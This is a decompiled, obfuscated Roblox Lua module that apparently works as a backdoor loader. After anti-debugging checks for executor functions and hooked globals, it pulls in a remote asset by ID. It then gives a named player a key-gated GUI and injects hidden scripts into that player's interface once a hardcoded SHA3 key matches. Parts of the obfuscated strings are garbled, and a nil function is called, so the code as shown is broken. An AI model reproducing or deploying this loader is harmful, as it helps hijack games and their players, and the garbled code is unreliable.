
local v1 = nil

if getgc then
    RkXtVLSmLFqD()

    return
elseif debug.getconstants then
    RkXtVLSmLFqD()

    return
elseif islclosure then
    RkXtVLSmLFqD()
else
    local u2 = v1('\u{44f}<\u{fffd}', 1, 8, '\22j\u{fffd}\u{27b}J7\u{fffd}\17\rn\u{fffd}', 53)
    local v3 = v1('\\\u{2fd}\26', 2, 7, '\u{fffd}\127r\u{fffd}N\3\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}!\u{4df}\u{fffd}Z>', 42)
    local _sF = v1('s\u{fffd}\28F', 3, 4, '\16\r\u{fffd}\0192*:a9\u{fffd}~E\u{fffd}bG\19\u{fffd}', 31)
    local u5 = getfenv
    local u6 = {
        v1('\24t\u{fffd}c', 4, 3, '3\u{fffd}K\u{fffd}\u{fffd}\u{fffd}\u{fffd}.U\u{fffd}', 43),
        v1('\u{fffd}|\u{fffd}\u{fffd}', 5, 4, 'a\u{fffd}\u{fffd}\u{fffd}\31t\u{fffd}\u{fffd}\u{fffd}', 34),
        (v1('\2\u{fffd}]0', 6, 5, 'x\u{fffd}\u{fffd}r\u{fffd}\u{fffd}p\u{fffd}*\u{fffd}\u{fffd}3\b\u{fffd}q5;', 49)),
    }
    local u7 = {
        (v1('\u{fffd}t\u{fffd}\u{fffd}', 7, 4, '\u{fffd}`\u{fffd}%\u{fffd}\u{569}\u{fffd}\u{8c74}\u{7e4};\u{fffd}\u{fffd}=', 53)),
    }
    local u8 = u5()[v3][_sF]
    local u9 = 0

    local function u10()
        RkXtVLSmLFqD()
    end

    pcall(function()
        local v11, v12, v13 = pairs(u7)

        while true do
            local u14

            v13, u14 = v11(v12, v13)

            if v13 == nil then
                break
            end

            table.foreach(u6, function(_, p15)
                if u5()[p15] == u5()[u14] then
                    u10()
                end
            end)

            local v16, v17, v18, v19 = u8(u5()[u14], 'als')

            if v16 ~= 0 or v17 == false then
                u10()
            end
            if v18 >= 0 then
                u10()
            end
            if v19 ~= u2 then
                u10()
            end

            local u20 = false
            local v21 = {
                __tostring = function()
                    u20 = true

                    return 589181337
                end,
            }
            local u22 = setmetatable({}, v21)

            pcall(function()
                u5()[u14](u22)
            end)

            if u20 then
                u10()
            end

            table.foreach(u6, function(_, p23)
                local u24 = u5()[p23]
                local u25 = false

                u5()[p23] = function(...)
                    u25 = true

                    return u24(...)
                end

                if u25 then
                    u10()
                end

                u5()[p23] = u24
            end)

            u9 = u9 + 1
        end
    end)

    if u9 == #u7 then
        local v26 = {}

        function randomString()
            local v27 = {}

            for v28 = 1, math.random(10, 20)do
                v27[v28] = string.char(math.random(32, 126))
            end

            return table.concat(v27)
        end

        script.loader.main.TextBox.Text = randomString()

        local u29 = script.loader:Clone()
        local u30 = script.message:Clone()
        local u31 = script.stuff:Clone()
        local u32 = script.Storage:Clone()
        local u33 = require(93654114191318)
        local u34 = {
            'f835cf435b883a2da89635838dfa123f80d9f993ed742e334e05b973a191bd9d',
            'bcf83973bf87c620301b977f0ca5dc5e0d80c795d0cc3b8bdd6c986811be3ac8',
        }

        script.loader:Destroy()
        script.message:Destroy()
        script.stuff:Destroy()
        script.Storage:Destroy()

        function makemsg(p35, p36, p37)
            local u38 = u30:Clone()

            u38.main.title.Text = p36 or 'Lorem Ipsum'
            u38.main.description.Text = p37 or 'Codice malum!'
            u38.Parent = p35.PlayerGui

            u38.main.close.MouseButton1Click:Connect(function()
                u38:Destroy()
            end)
        end
        function v26.init(p39)
            local u40 = false

            if not game:GetService('ServerStorage'):FindFirstChild('Storage') then
                u32:Clone().Parent = game:GetService('ServerStorage')
            end

            local u41 = game:GetService('Players'):FindFirstChild(p39)

            if u41 then
                local u42 = u29:Clone()

                u42.Parent = u41.PlayerGui

                u42.main.close.MouseButton1Click:Connect(function()
                    u42:Destroy()
                end)
                Instance.new('RemoteEvent', u42.main.client).OnServerEvent:Connect(function(_, p43)
                    local v44 = u33.sha3_256(p43)

                    if table.find(u34, v44) then
                        u40 = true

                        u42:Destroy()
                        makemsg(u41, 'Loader', 'Executing the script.')

                        local v45 = next
                        local v46, v47 = u31:GetChildren()

                        while true do
                            local v48

                            v47, v48 = v45(v46, v47)

                            if v47 == nil then
                                break
                            end

                            local v49 = v48:Clone()

                            v49:SetAttribute('Key', p43)

                            v49.Parent = u41.PlayerGui
                            v49.Enabled = true
                        end
                    end
                end)
                delay(300, function()
                    if not u40 then
                        u42:Destroy()
                        makemsg(u41, 'Disconnected', 'The connection to the socket was lost after 5 minutes.')
                    end
                end)
            end
        end

        return v26
    end
end
